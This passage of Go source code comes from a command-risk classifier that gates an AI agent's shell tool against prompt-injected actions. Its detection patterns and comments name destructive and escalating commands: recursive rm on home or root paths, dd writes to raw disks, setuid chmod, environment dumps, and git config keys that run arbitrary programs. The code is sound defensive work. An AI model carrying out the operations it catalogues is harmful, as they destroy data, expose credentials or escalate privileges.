		if strings.HasPrefix(a, "--on-download-") || strings.HasPrefix(a, "--on-bt-download-") {
			return true
		}
	}
	return false
}

func classifyKnownCommand(tokens []string, repo *gitRepoCtx) RiskClass {
	if len(tokens) == 0 {
		return Safe
	}

	// Resolve the program name from its basename so /bin/rm, /usr/bin/curl
	// and ./sh classify the same as their bare names in any pipe stage.
	first := commandName(tokens[0])

	// Environment dumps are equivalent to reading the process's credential
	// store; they are never safe even when used benignly.
	if first == "printenv" && printenvDumpsAll(tokens) {
		return SystemWrite
	}

	// man runs the -P/--pager value through `sh -c`, -H/--html launches a
	// browser command, and -C/--config-file loads arbitrary pager/formatter defs.
	if first == "man" && manRunsProgram(tokens[1:]) {
		return CodeExecution
	}

	// bat, delta, and ack execute their --pager value as a command.
	if (first == "bat" || first == "delta" || first == "ack") && pagerFlagRunsProgram(tokens[1:]) {
		return CodeExecution
	}

	// aria2c executes hook scripts on download lifecycle events.
	if first == "aria2c" && aria2cRunsHook(tokens[1:]) {
		return CodeExecution
	}

	// odek self-invocations can reach human-gated trust mutations (`odek memory
	// promote`, `odek memory extended confirm`, `odek skill promote --force`).
	// Treating the whole binary as system_write prevents a prompt-injected agent
	// from using the shell tool to flip its own taint gates.
	if first == "odek" {
		return SystemWrite
	}

	// Blocked
	if isBlocked(tokens) {
		return Blocked
	}

	// A non-static $(…)/`…` expansion in a mutating command is the same
	// threat as `cat file | xargs rm`: the real path is unknowable, so
	// fail closed. Static `$(echo /)` is inlined by substValue first.
	if hasDynamicSubst(tokens) && xargsDangerousVerb(first) {
		return Unknown
	}

	// Destructive
	if isDestructive(first, tokens) {
		return Destructive
	}

	// Persistence: writes aimed at deferred-execution targets.
	// Checked before SystemWrite so shell-profile and hook writes keep the
	// distinct persistence class instead of collapsing into system_write.
	if isPersistenceWrite(first, tokens) {
		return Persistence
	}

	// System write
	if isSystemWrite(first, tokens) {
		return SystemWrite
	}

	// Irreversible git data-loss verbs (clean -f, reset --hard, checkout --,
	// restore, branch -D, stash drop/clear, reflog expire) destroy uncommitted
	// work or delete history with no undo. They were previously classified
	// Safe because git is a "network" command whose non-remote subcommands
	// fell through every check — a prompt-injection payload could wipe a
	// working tree with zero friction. They now require explicit approval
	// (system_write → prompt by default), like other irreversible mutations.
	if first == "git" && (isGitDataLoss(tokens) || gitRetargetsFilesystem(tokens) || gitApplyWritesOutsideWorkTree(tokens)) {
		return SystemWrite
	}

	// git submodule foreach runs an arbitrary inner command in every
	// submodule; classify that command, not the outer git verb.
	if first == "git" {
		if inner := gitSubmoduleForeachInner(tokens); inner != "" {
			return CodeExecution
		}
	}

	// docker / docker-compose: inspect stays safe, run/build executes
	// image code, pull is egress, prune/image+volume rm is hard to undo.
	// Unrecognised verbs stay unknown (deny), matching fail-closed.
	if first == "docker" || first == "docker-compose" || first == "podman" || first == "nerdctl" {
		return classifyContainerCLI(first, tokens)
	}
	if first == "direnv" {
		return classifyDirenv(tokens)
	}
	if first == "gh" {
		return classifyGH(tokens)
	}
	if first == "kubectl" || first == "helm" || first == "terraform" {
		return classifyInfraCLI(first, tokens)
	}
	if first == "hugo" {
		return classifyHugo(tokens)
	}
	if first == "aws" || first == "gcloud" || first == "az" || first == "gsutil" {
		if networkInfoQuery(tokens) {
			return Safe
		}
		// Only the narrow local-to-object-store upload forms are classified;
		// every other subcommand keeps failing closed.
		if cloudUploadForm(first, tokens[1:]) {
			return NetworkUpload
		}
		return Unknown
	}

	// Code execution checks (pipe to shell, eval, -e/-c flags)
	if isCodeExecution(first, tokens, repo) {
		return CodeExecution
	}

	// Network egress
	if isNetworkEgress(first, tokens) {
		return NetworkEgress
	}

	// Install
	if isInstall(first, tokens) {
		return Install
	}

	// Local write
	if isLocalWrite(first, tokens) {
		return LocalWrite
	}

	// Any argument that names a system path (read or write) — broader than
	// isSystemWrite's redirect-only check above, which runs earlier so a
	// redirect to a system path beats the LocalWrite classification.
	// Display verbs without a redirect only print the string; they do not
	// open it (`echo /etc/passwd` is Safe, `cat /etc/shadow` is not).
	if !displayVerbs[first] && touchesSystemPath(tokens[1:]) {
		return SystemWrite
	}
	if displayVerbs[first] && stageHasOutputRedirect(tokens) && touchesSystemPath(tokens[1:]) {
		return SystemWrite
	}

	// Fail closed: a recognised command used benignly is Safe; an
	// unrecognised verb is Unknown (deny-by-default). An empty token slice
	// (e.g. an assignment-only command after unwrapping) is Safe.
	if len(tokens) == 0 || isKnownCommandName(first) {
		return Safe
	}
	return Unknown
}

// ── Detection helpers ──────────────────────────────────────────────────

// blockDevicePrefixes are raw disk device paths. Writing to any of these
// (via dd of=, or a redirect) destroys a whole disk/partition.
var blockDevicePrefixes = []string{
	"/dev/sd", "/dev/nvme", "/dev/vd", "/dev/hd", "/dev/xvd",
	"/dev/mmcblk", "/dev/disk", "/dev/loop", "/dev/dm-",
	"/dev/md", "/dev/mapper/", "/dev/rdisk", "/dev/rsd", "/dev/nbd",
	"/dev/zram", "/dev/pmem", "/dev/sr", "/dev/mem", "/dev/kmem", "/dev/port",
}

// devicePathForms returns the spellings of a path value the kernel could end
// up opening: the value with `.`/`//` components cleaned (and `..` resolved
// the way the kernel does, after symlinks) so `/dev/./sda`, `/dev//sda` and
// `/dev/../dev/sda` name /dev/sda. An unresolvable value yields its lexical
// clean form only.
func devicePathForms(value string) []string {
	value = expandShellTokenPath(value)
	if !filepath.IsAbs(value) {
		return nil
	}
	forms := []string{filepath.Clean(value)}
	if resolved, err := resolvePathTarget(value); err == nil && resolved != forms[0] {
		forms = append(forms, resolved)
	}
	return forms
}

func isBlockDevice(path string) bool {
	for _, form := range devicePathForms(path) {
		for _, p := range blockDevicePrefixes {
			if strings.HasPrefix(form, p) {
				return true
			}
		}
	}
	return false
}

// isRawDevicePath reports whether a path value names anything under /dev that
// is not a stdio alias or discard device. Writing through such a node reaches
// a driver or a disk, so it is never a plain file write, whatever the node's
// name or spelling (`/dev/md0`, `/dev/./sda`, `/dev/s?a`).
func isRawDevicePath(path string) bool {
	value := expandShellTokenPath(path)
	if !filepath.IsAbs(value) {
		return false
	}
	if isDirectBenignDevice(value) {
		return false
	}
	for _, form := range devicePathForms(path) {
		if !strings.HasPrefix(form, "/dev/") || isBenignCharDevice(form) {
			continue
		}
		return true
	}
	return false
}

func isBlocked(tokens []string) bool {
	// A fully-specified dd write to a raw block device is unrecoverable and
	// blocked even in YOLO mode. A bare `dd if=… of=/dev/sda` (no other
	// operands) is still caught by isDestructive (deny-by-default but
	// overridable for legitimate disk imaging in godmode).
	if len(tokens) >= 4 && commandName(tokens[0]) == "dd" {
		for i, tok := range tokens {
			if strings.HasPrefix(tok, "of=") && containsBlockDevice(tok) {
				return true
			}
			// of= /dev/sda (value as a separate token)
			if tok == "of=" && i+1 < len(tokens) && isBlockDevice(tokens[i+1]) {
				return true
			}
		}
	}
	return false
}

func containsBlockDevice(tok string) bool {
	// Match only real block devices via prefix checks on the path value —
	// NOT any substring, so a regular file that merely lives under a
	// directory named like a device (e.g. of=/tmp/dev/sda) is not treated
	// as an unrecoverable raw-disk write.
	value := tok
	if idx := strings.Index(value, "="); idx >= 0 {
		value = value[idx+1:]
	}
	return isBlockDevice(value)
}

// rmRecursiveOrForce reports whether rm's flags include a recursive or force
// option, in any spelling: -r, -R, -f, combined (-rf, -fr, -rfv, -Rf),
// long (--recursive, --force, --no-preserve-root), or a shell default
// substitution whose default value is a flag string such as ${X:--rf}.
func rmRecursiveOrForce(tokens []string) bool {
	for _, tok := range tokens[1:] {
		switch tok {
		case "--recursive", "--force", "--no-preserve-root", "-R":
			return true
		}
		if strings.HasPrefix(tok, "--") {
			continue
		}
		if strings.HasPrefix(tok, "-") {
			for _, r := range tok[1:] {
				if r == 'r' || r == 'R' || r == 'f' {
					return true
				}
			}
		}
		// Fail closed on ${VAR:-<flags>} / ${VAR:--rf}: the shell expands
		// the default when VAR is unset, so a token that looks like a
		// substitution whose default contains rm flags executes as those flags.
		if strings.HasPrefix(tok, "${") && strings.Contains(tok, ":-") {
			if idx := strings.Index(tok, ":-"); idx >= 0 {
				defaultVal := tok[idx+2:]
				if strings.Contains(defaultVal, "-") && strings.ContainsAny(defaultVal, "rRf") {
					return true
				}
			}
		}
	}
	return false
}

// isWipeTarget reports whether an rm argument denotes a catastrophic target:
// any absolute path outside /tmp and /workspace, or a relative target that
// expands to the current/parent/home directory or a glob. A leading `./` is
// normalized so `rm -rf ./` and `rm -rf ./..` are caught the same as `.` and
// `..`.
func isWipeTarget(tok string) bool {
	if strings.HasPrefix(tok, "/") {
		// Clean resolves traversal (e.g. /tmp/../home → /home) so the /tmp
		// carve-out can only exempt paths that really live under tmp.
		cleaned := filepath.Clean(tok)
		if cleaned == "/" {
			return true
		}
		exempt := cleaned == "/tmp" || strings.HasPrefix(cleaned, "/tmp/") ||
			cleaned == "/workspace" || strings.HasPrefix(cleaned, "/workspace/")
		return !exempt
	}
	// Strip every leading `./` so `./` → `.`, `./..` → `..`, and
	// `././.` / `./././.` collapse to `.` (a single-prefix strip left
	// `././.` as `./.`, which missed the wipe-target match).
	for strings.HasPrefix(tok, "./") {
		tok = tok[2:]
		if tok == "" {
			return true
		}
	}
	// A trailing slash names the same directory ("$PWD/", "${HOME}/",
	// "~root/"), and residual quote characters do not change the target.
	tok = strings.Trim(tok, "\"'")
	if trimmed := strings.TrimRight(tok, "/"); trimmed != "" {
		tok = trimmed
	}
	switch tok {
	case "*", ".", "..", "~", "$HOME", "$PWD", "${HOME}", "${PWD}":
		return true
	}
	// Globs/expansions rooted at cwd/parent/home: ./*, ../, ~/, $HOME/*
	for _, p := range []string{"~/", "$HOME", "${HOME}", "../", "./*"} {
		if strings.HasPrefix(tok, p) {
			return true
		}
	}
	// `~name` is that account's home directory (`~root`, `~nobody`), `~+` and
	// `~-` the current and previous directory: every one is a home-level wipe.
	if strings.HasPrefix(tok, "~") {
		return true
	}
	// $PWD / ${PWD} followed by a path that cleans to the directory itself,
	// its parent, or a glob over it.
	for _, p := range []string{"$PWD/", "${PWD}/"} {
		if rest, ok := strings.CutPrefix(tok, p); ok {
			rest = filepath.Clean(rest)
			if rest == "." || rest == ".." || rest == "*" || strings.HasPrefix(rest, "../") {
				return true
			}
		}
	}
	return false
}

func isDestructive(first string, tokens []string) bool {
	// Machine power-control commands halt or reboot the host, killing the
	// agent's own session and any in-flight work. They are deny-by-default
	// (overridable in godmode) with an accurate label rather than the opaque
	// "unknown" they previously fell through to. init/telinit are only flagged
	// when given a halt/reboot/single-user runlevel, since bare `init` is rare
	// and a runlevel argument is what makes the call destructive.
	switch first {
	case "shutdown", "reboot", "halt", "poweroff":
		return true
	case "init", "telinit":
		return hasAny(tokens, "0", "6", "1", "s", "S")
	}

	// rm with a recursive/force flag aimed at a root path or a "wipe" target.
	if first == "rm" {
		if !rmRecursiveOrForce(tokens) {
			return false
		}
		for _, tok := range tokens[1:] {
			if isWipeTarget(tok) {
				return true
			}
		}
		return false
	}

	// shred permanently overwrites its targets — irreversible. Like rm, it is
	// only destructive when aimed at a raw block device or a catastrophic wipe
	// target (an absolute path outside the work/temp dirs, the home dir, etc.);
	// shredding a local working file falls through to local_write below.
	if first == "shred" {
		for _, tok := range tokens[1:] {
			if strings.HasPrefix(tok, "-") {
				continue
			}
			if isBlockDevice(tok) || isWipeTarget(tok) {
				return true
			}
		}
		return false
	}

	// find -delete removes every matched file; rsync --delete / --remove-source-files
	// can wipe a directory tree. Both are unrecoverable bulk deletion, equivalent to
	// rm -rf, so they classify as destructive.
	if first == "find" && hasAny(tokens, "-delete") {
		return true
	}
	if first == "rsync" && hasAnyRsyncDelete(tokens) {
		return true
	}
	// tar --remove-files deletes every archived source once it is written.
	if first == "tar" && tarOptions.parse(tokens[1:]).has("--remove-files") {
		return true
	}
	// zip -m/--move and 7z -sdel delete the sources once they are archived.
	if (first == "zip" && zipMovesSources(tokens)) || (sevenZipNames[first] && sevenZipDeletesSources(tokens)) {
		return true
	}
	if first == "rsync" {
		for _, dest := range writeDestinations(first, tokens) {
			if ClassifyPath(dest) == Destructive {
				return true
			}
		}
	}

	if !destructivePrefixes[first] || len(tokens) < 2 {
		return false
	}

	// mkfs, fdisk, parted, etc. — any usage is destructive
	if first != "dd" {
		return len(tokens) >= 1
	}

	// dd writing to a raw block device (of=/dev/sda etc.) is destructive.
	// Match only real block devices via containsBlockDevice/isBlockDevice —
	// NOT any "/dev/" substring, so benign discards like of=/dev/null and
	// of=/dev/stdout are not misclassified.
	for _, tok := range tokens {
		if strings.HasPrefix(tok, "of=") && (containsBlockDevice(tok) || isRawDevicePath(tok)) {
			return true
		}
		if tok == "of=" && len(tokens) > 1 {
			for j := range tokens {
				if isBlockDevice(tokens[j]) {
					return true
				}
			}
		}
	}
	return false
}

func isSystemWrite(first string, tokens []string) bool {
	if first == "sudo" {
		return true
	}
	if systemPrefixes[first] {
		return true
	}
	// kill pid 1 (init) or broadcast pid -1 is host-level, not a
	// hung-test cleanup. Ordinary kill/pkill stay safe via safeCommands.
	if first == "kill" && killTargetsInitOrBroadcast(tokens) {
		return true
	}
	if hostInspectorMutates(first, tokens) {
		return true
	}
	if credentialStoreAccess(first, tokens) {
		return true
	}
	if first == "sysctl" && hasAny(tokens, "-w", "--write") {
		return true
	}
	// chmod that sets the setuid/setgid bit is privilege escalation regardless
	// of the target path: a setuid binary runs with its owner's privileges, so
	// `chmod u+s`, `chmod 4755`, `chmod 6755`, etc. must require approval. Plain
	// chmod (e.g. `chmod +x script.sh`) stays local_write below.
	if first == "chmod" && chmodSetsSUIDGID(tokens) {
		return true
	}
	// install -m / mkdir -m / mknod -m set the same mode bits at creation.
	if (first == "install" || first == "mkdir" || first == "mknod") && modeOptionSetsSUIDGID(first, tokens) {
		return true
	}
	// A filesystem-mutating command (cp/mv/tee/ln/install/touch/mkdir/chmod/…)
	// whose operand is a system path writes outside the workspace — classic
	// persistence/escalation (e.g. `cp x /etc/cron.d/job`, `tee /usr/bin/foo`,
	// `mv x /etc/profile.d/y`). isLocalWrite would otherwise short-circuit these
	// to local_write (auto-allow) before the touchesSystemPath fallback runs,
	// because that fallback only fires for commands that fell through every
	// write check. Escalate them here so they prompt instead.
	if (writePrefixes[first] && !commandOnlyReads(first, tokens)) || first == "ln" || first == "install" {
		for _, tok := range tokens[1:] {
			if shellPathIsSensitive(tok) {
				return true
			}
		}
	}
	// An operand naming a home directory itself (or a directory above one)
	// takes ~/.ssh, the shell rc files and the odek trust anchors with it,
	// although "~" on its own is not a sensitive path.
	if mutatesHomeRoot(first, tokens) {
		return true
	}
	// Directory destinations and rsync's final operand: the file that lands
	// is <dir>/<basename(src)>, so a rc file moved into $HOME is a rc write.
	for _, dest := range writeDestinations(first, tokens) {
		if shellPathIsSensitive(dest) {
			return true
		}
	}
	// Check redirect targets for sensitive paths
	for _, tok := range tokens {
		if isRedirectToken(tok) {
			continue
		}
		if shellPathIsSensitive(tok) {
			// Check if it's a redirect target (token follows a redirect op)
			for i, t := range tokens {
				if isRedirectToken(t) && i+1 < len(tokens) && tokens[i+1] == tok {
					return true
				}
			}
		}
	}
	// dd of=... writes its output to an arbitrary path; catch writes to
	// rc files and trust anchors that would otherwise slip through as safe.
	if first == "dd" {
		for _, tok := range tokens {
			if strings.HasPrefix(strings.ToLower(tok), "of=") && shellPathIsSensitive(tok) {
				return true
			}
		}
	}
	return false
}

// homeRootInPlaceMutators change their operands in place, recursively with
// -R/-r: on a home directory that reaches ~/.ssh, the shell rc files and the
// odek trust anchors (chmod -R 777 ~ makes them world-writable, gzip -r ~
// replaces each of them).
var homeRootInPlaceMutators = map[string]bool{
	"chmod": true, "chown": true, "chgrp": true, "chattr": true, "setfacl": true,
	"gzip": true, "pigz": true, "xz": true, "bzip2": true, "zstd": true, "lz4": true,
}

// mutatesHomeRoot reports whether a command moves or rewrites a home
// directory as a whole: an mv source operand, or an operand of an in-place
// mutator, that names a home directory or one of its ancestors. Moving files
// into the home directory (an mv destination) is not covered.
func mutatesHomeRoot(first string, tokens []string) bool {
	var operands []string
	switch {
	case first == "mv":
		operands = mvSourceOperands(tokens)
	case homeRootInPlaceMutators[first]:
		operands = tokens[1:]
	default:
		return false
	}
	for _, tok := range operands {
		if namesHomeOrAncestor(tok) {
			return true
		}
	}
	return false
}

// mvSourceOperands returns the source operands of an mv invocation: every
// operand when -t/--target-directory names the destination, otherwise all but
// the last one.
func mvSourceOperands(tokens []string) []string {
	var operands []string
	target := false
	endOpts := false
	for i := 1; i < len(tokens); i++ {
		tok := tokens[i]
		switch {
		case endOpts || tok == "-" || !strings.HasPrefix(tok, "-"):
			operands = append(operands, tok)
		case tok == "--":
			endOpts = true
		case strings.HasPrefix(tok, "--"):
			name, _, hasVal := strings.Cut(tok[2:], "=")
			switch {
			case len(name) >= 2 && strings.HasPrefix("target-directory", name):
				target = true
				if !hasVal {
					i++
				}
			case len(name) >= 2 && strings.HasPrefix("suffix", name) && !hasVal:
				i++
			}
		default:
			for j := 1; j < len(tok); j++ {
				if tok[j] == 't' || tok[j] == 'S' {
					target = target || tok[j] == 't'
					if j == len(tok)-1 {
						i++ // the value is the next word
					}
					break
				}
			}
		}
	}
	if target || len(operands) == 0 {
		return operands
	}
	return operands[:len(operands)-1]
}

// namesHomeOrAncestor reports whether a shell token names an account's home
// directory itself (`~`, `$HOME`, `~user`, /home/user, with or without a
// trailing slash) or a directory above one, such as /home or /Users.
func namesHomeOrAncestor(tok string) bool {
	p := expandShellTokenPath(strings.Trim(tok, `"'`))
	if !filepath.IsAbs(p) {
		return false
	}
	p = filepath.Clean(p)
	lowerP := FoldPathCase(p)
	for _, home := range append(currentHomeDirs(), accountHomes(p)...) {
		if home == "" {
			continue
		}
		if pathWithin(FoldPathCase(filepath.Clean(home)), lowerP) {
			return true
		}
	}
	return false
}

// chmodSetsSUIDGID reports whether a chmod invocation sets the setuid or setgid
// bit, either symbolically (u+s, g+s, +s, u=rws, a=rwxs, …) or via an octal
// mode whose leading special-permission digit includes 4 (setuid) or 2
// (setgid) — e.g. 4755, 2755, 6755. A plain 3- or 4-digit mode with a 0
// special digit (0755) does not.
//
// Only the mode argument (the first non-flag operand) is inspected; trailing
// tokens are filenames and must not trigger on an incidental "+...s" or octal
// shape (e.g. a file named build+gen.s).
func chmodSetsSUIDGID(tokens []string) bool {
	args := tokens[1:]
	// chmod --reference copies mode bits including setuid/setgid.
	for _, o := range chmodOptions.parse(args).opts {
		if o.unique() && o.is("--reference") {
			return true
		}
	}
	for i := 0; i < len(args); {
		tok := args[i]
		if strings.HasPrefix(tok, "-") {
			// GNU chmod takes a symbolic mode that begins with '-' (`-x,u+s`,
			// `-w,g+s`) as the mode operand, not as an option. Anything built
			// only from mode characters is inspected as a mode; if it does not
			// set a special bit the scan continues, since the real mode (or a
			// file) may follow.
			if !symbolicModeLike(tok) {
				// A flag (e.g. -R, --recursive); --reference takes a file name
				// that is not the mode.
				_, i = chmodOptions.option(args, i)
				continue
			}
			if modeSetsSUIDGID(tok) {
				return true
			}
			i++
			continue
		}
		// Symbolic clauses that set the 's' permission (u+s, g+s, a+s, +s,
		// ug+rs, u=rws, a=rwxs, …) and octal modes whose special-permission
		// digits (everything but the last three) include 2 or 4: 04755 and
		// 4755 set setuid; 0755 / 1755 (sticky only) and 3-digit modes do not.
		// First non-flag operand is the mode; everything after is a filename.
		return modeSetsSUIDGID(tok)
	}
	return false
}

// chmodOptions is the grammar of chmod's own options: --reference is the only
// one that takes a value.
var chmodOptions = optSpec{
	long:           longTable("reference", "changes silent quiet verbose recursive preserve-root no-preserve-root help version"),
	abbrev:         true,
	ignoreDashDash: true,
}

// symbolicModeLike reports whether a dash-leading chmod word is spelled only
// with symbolic-mode characters, so it can be the mode operand rather than an
// option (`-x`, `-w,g+s`, `-rwx,u+s`; `-R`, `-v` and long options are not).
func symbolicModeLike(tok string) bool {
	if len(tok) < 2 || strings.HasPrefix(tok, "--") {
		return false
	}
	for i := 1; i < len(tok); i++ {
		if !strings.ContainsRune("rwxXstugoa,+=-", rune(tok[i])) {
			return false
		}
	}
	return true
}

// modeSetsSUIDGID reports whether a single mode word (symbolic or octal) sets
// the setuid or setgid bit.
func modeSetsSUIDGID(mode string) bool {
	if plus := strings.IndexByte(mode, '+'); plus >= 0 && strings.ContainsRune(mode[plus+1:], 's') {
		return true
	}
	if eq := strings.IndexByte(mode, '='); eq >= 0 && strings.ContainsRune(mode[eq+1:], 's') {
		return true
	}
	if isOctalMode(mode) && len(mode) >= 4 {
		for _, d := range mode[:len(mode)-3] {
			if d >= '2' && d <= '7' {
				return true
			}
		}
	}
	return false
}

// modeOptionSetsSUIDGID reports whether an install/mkdir/mknod invocation
// passes a -m/--mode value that sets the setuid or setgid bit, in any
// spelling: `-m 4755`, `-m4755`, `-Dm4755`, `--mode=u+s`, `--mode u+s`.
func modeOptionSetsSUIDGID(first string, tokens []string) bool {
	if len(tokens) == 0 {
		return false
	}
	for _, mode := range modeOptions[first].parse(tokens[1:]).values("-m", "--mode") {
		if mode != "" && chmodSetsSUIDGID([]string{"chmod", mode}) {
			return true
		}
	}
	return false
}

// modeOptions are the option grammars of the coreutils that take a creation
// mode. -Z (SELinux context) is a flag in all of them, so `-Zm4755` still
// carries a mode.
var modeOptions = map[string]optSpec{
	"install": {
		short: "gmotS",
		long: longTable("mode owner group target-directory suffix strip-program",
			"backup compare directory create-leading-dirs no-target-directory preserve-timestamps strip verbose debug context preserve-context"),
		abbrev: true,
	},
	"mkdir": {short: "m", long: longTable("mode", "parents verbose context"), abbrev: true},
	"mknod": {short: "m", long: longTable("mode", "context"), abbrev: true},
}

// isOctalMode reports whether s is composed entirely of octal digits (0-7).
func isOctalMode(s string) bool {
	if s == "" {
		return false
	}
	for _, r := range s {
		if r < '0' || r > '7' {
			return false
		}
	}
	return true
}

func isLocalWrite(first string, tokens []string) bool {
	if commandOnlyReads(first, tokens) && !stageHasOutputRedirect(tokens) {
		return false
	}
	if formattingMutates(first, tokens) {
		return true
	}
	// echo without redirect is safe (just displaying text)
	if first == "echo" {
		return stageHasOutputRedirect(tokens)
	}
	if writePrefixes[first] {
		return true
	}
	// gh run download / release download write the fetched files locally.
	if first == "gh" && ghWritesLocalFiles(tokens) {
		return true
	}
	// find -fprint/-fprintf write match lists to a file (arbitrary path)
	if first == "find" && hasAny(tokens, "-fprint", "-fprintf") {
		return true
	}
	// Any command with an output redirect to a file is a write
	return stageHasOutputRedirect(tokens)
}

func isNetworkEgress(first string, tokens []string) bool {
	if !networkPrefixes[first] {
		return false
	}
	// git subcommands that inherently contact a remote.
	if first == "git" {
		sub, args := gitSubcommandAndArgs(tokens)
		return gitContactsRemote(sub, tokens, args)
	}
	// openssl version/dgst stay local; s_client and friends open a socket.
	if first == "openssl" {
		return opensslContactsRemote(tokens)
	}
	// gh contacts GitHub for everything except help, version and completion;
	// an unrecognised verb counts as network-capable too (its own class,
	// unknown, is decided by classifyGH).
	if first == "gh" {
		return ghContactsNetwork(tokens)
	}
	// rsync: any non-flag operand containing `:` names a remote — the
	// implicit-current-user ssh form (host:/path, no `@`), the rsync://
	// scheme, and the legacy host::module form all carry one. A colon in a
	// local filename is rare enough that prompting on it is acceptable
	// fail-closed behaviour.
	if first == "rsync" {
		for _, tok := range tokens[1:] {
			if strings.HasPrefix(tok, "-") {
				continue
			}
			if strings.Contains(tok, ":") {
				return true
			}
		}
		return false
	}
	// Help/version queries do not open a socket (`curl --help`, `wget
	// --version`, `ssh -V`). Bare `curl` / `wget` still egress: they
	// wait for a URL or fetch a default target.
	if networkInfoQuery(tokens) {
		return false
	}
	// All other network commands are inherently egress
	return true
}

func networkInfoQuery(tokens []string) bool {
	if len(tokens) < 2 {
		return false
	}
	for _, t := range tokens[1:] {
		if interpreterInfoFlags[t] {
			continue
		}
		return false
	}
	return true
}

// gitCodeExecConfigKeys are git config keys whose values cause arbitrary
// command execution when set via -c/--config-env or git config.
var gitCodeExecConfigKeys = map[string]bool{
	"core.pager":        true,
	"core.fsmonitor":    true,
	"credential.helper": true,
	"core.hookspath":    true, "core.editor": true, "sequence.editor": true, "core.sshcommand": true,
	"core.askpass": true, "core.gitproxy": true, "core.alternaterefscommand": true,
	"uploadpack.packobjectshook": true, "gpg.program": true,
}

// gitConfigKeyRunsProgram reports whether a (lower-cased) git config key names
// a program or shell snippet git spawns: the fixed keys above plus the
// per-URL / per-remote / per-format variants (credential.<url>.helper,
// remote.<name>.uploadpack, gpg.<format>.program).
func gitConfigKeyRunsProgram(key string) bool {
	if gitCodeExecConfigKeys[key] {
		return true
	}
	switch {
	case strings.HasPrefix(key, "include.") || strings.HasPrefix(key, "includeif."),
		// An included file can set any key above; config-defined hooks and
		// interactive diff filters are programs git spawns.
		strings.HasPrefix(key, "hook.") && strings.HasSuffix(key, ".command"),
		key == "interactive.difffilter",
		strings.HasPrefix(key, "credential.") && strings.HasSuffix(key, ".helper"),
		strings.HasPrefix(key, "remote.") && (strings.HasSuffix(key, ".uploadpack") || strings.HasSuffix(key, ".receivepack")),
		strings.HasPrefix(key, "gpg.") && strings.HasSuffix(key, ".program"):
		return true
	}
	return false
}

// gitProgramOptions are the long options of network subcommands whose value is
// a program git runs locally to reach the "remote" (or a template directory
// whose hooks are copied into the new repository). git accepts any unambiguous
// prefix of a long option, so a prefix of one of these is flagged too.
var gitProgramOptions = []string{"upload-pack", "receive-pack", "exec", "template"}

// gitRunsProgramOption reports whether the subcommand arguments carry a
// program-valued option (--upload-pack, -u on clone, --receive-pack, --exec,
// --template).
func gitRunsProgramOption(sub string, args []string) bool {
	switch sub {
	case "send-email":
		return gitSendEmailRunsProgram(args)
	case "clone", "fetch", "pull", "ls-remote", "push", "fetch-pack",
		"send-pack", "archive", "init":
	default:
		return false
	}
	for _, a := range args {
		if a == "--" {
			break
		}
		if strings.HasPrefix(a, "--") {
			name, _, _ := strings.Cut(a[2:], "=")
			if name == "" {
				continue
			}
			for _, opt := range gitProgramOptions {
				if strings.HasPrefix(opt, name) {
					return true
				}
			}
			continue
		}
		// clone -u <upload-pack>, also fused (-u/path) or clustered (-vu path).
		if sub == "clone" && isShortFlagToken(a) {
			for _, c := range a[1:] {
				if c == 'u' {
					return true
				}
				if strings.ContainsRune("obcj", c) {
					break
				}
			}
		}
	}
	return false
}

// gitSendEmailCommandOptions are the send-email options whose value is a
// command git runs (Getopt::Long accepts unambiguous prefixes, so a prefix of
// at least four characters counts).
var gitSendEmailCommandOptions = []string{"sendmail-cmd", "to-cmd", "cc-cmd", "header-cmd"}

// gitSendEmailRunsProgram reports whether git send-email arguments name a
// program to run: a *-cmd option, or an --smtp-server value that is a path
// (git runs a path-valued SMTP server as a sendmail-like program; a host name
// carries no slash).
func gitSendEmailRunsProgram(args []string) bool {
	for i := 0; i < len(args); i++ {
		a := args[i]
		if a == "--" {
			return false
		}
		if !strings.HasPrefix(a, "--") {
			continue
		}
		name, value, hasValue := strings.Cut(a[2:], "=")
		for _, opt := range gitSendEmailCommandOptions {
			if len(name) >= 4 && strings.HasPrefix(opt, name) {
				return true
			}
		}
		if name != "smtp-server" {
			continue
		}
		if !hasValue {
			if i+1 >= len(args) {
				return true
			}
			i++
			value = args[i]
		}
		if gitSMTPServerIsProgram(value) {
			return true
		}
	}
	return false
}

// gitSMTPServerIsProgram reports whether an smtp-server value names a program
// rather than a host: anything path-shaped, empty, or only known at run time.
func gitSMTPServerIsProgram(value string) bool {
	return value == "" || strings.ContainsAny(value, "/~$`\\") || strings.HasPrefix(value, ".") ||
		hasDynamicSubstitution(value)
}

// isGitCodeExecution reports whether a git invocation carries a config override
// or subcommand that can execute arbitrary shell code. It deliberately errs on
// the side of classification rather than parsing the full git config grammar:
// aliases whose value starts with "!" run shell commands, and a small set of
// core/credential keys spawn pagers or helpers.
func isGitCodeExecution(tokens []string) bool {
	for i := 0; i < len(tokens); i++ {
		tok := tokens[i]
		if tok == "git" {
			continue
		}

		var val string
		consumed := false
		switch {
		case tok == "-c" || tok == "--config-env" || tok == "--config":
			if i+1 < len(tokens) {
				val = tokens[i+1]
				consumed = true
			}
		case strings.HasPrefix(tok, "--config="):
			val = tok[len("--config="):]
		case strings.HasPrefix(tok, "-c"):
			val = tok[2:]
		case strings.HasPrefix(tok, "--config-env="):
			val = tok[len("--config-env="):]
		case !strings.HasPrefix(tok, "-"):
			// Once we hit the subcommand, global options are done.
			if tok == "config" {
				return true
			}
			if tok == "filter-branch" {
				for _, a := range tokens[i+1:] {
					switch {
					case a == "--tree-filter", a == "--index-filter",
						a == "--msg-filter", a == "--commit-filter",
						a == "--tag-name-filter", a == "--parent-filter":
						return true
					case strings.HasPrefix(a, "--tree-filter="),
						strings.HasPrefix(a, "--index-filter="),
						strings.HasPrefix(a, "--msg-filter="),
						strings.HasPrefix(a, "--commit-filter="),
						strings.HasPrefix(a, "--tag-name-filter="),
						strings.HasPrefix(a, "--parent-filter="):
						return true
					}
				}
			}
		}

		if consumed {
			i++
		}
		if val == "" {
			continue
		}

		key, value, _ := strings.Cut(val, "=")
		key = strings.ToLower(key)
		if strings.HasPrefix(key, "alias.") && strings.HasPrefix(value, "!") {
			return true
		}
		if strings.HasPrefix(key, "submodule.") && strings.HasSuffix(key, ".update") && strings.HasPrefix(value, "!") {
			return true
		}
		// send-email's sendmailcmd/tocmd/cccmd/headercmd (also per identity)
		// are commands, and a path-valued smtpserver is a program.
		if strings.HasPrefix(key, "sendemail.") &&
			(strings.HasSuffix(key, "cmd") || strings.HasSuffix(key, ".smtpserver") && gitSMTPServerIsProgram(value)) {
			return true
		}
		if gitConfigKeyRunsProgram(key) || strings.HasPrefix(key, "filter.") || strings.HasPrefix(key, "diff.") || strings.HasPrefix(key, "merge.") {
			return true
		}
	}
	sub, args := gitSubcommandAndArgs(tokens)
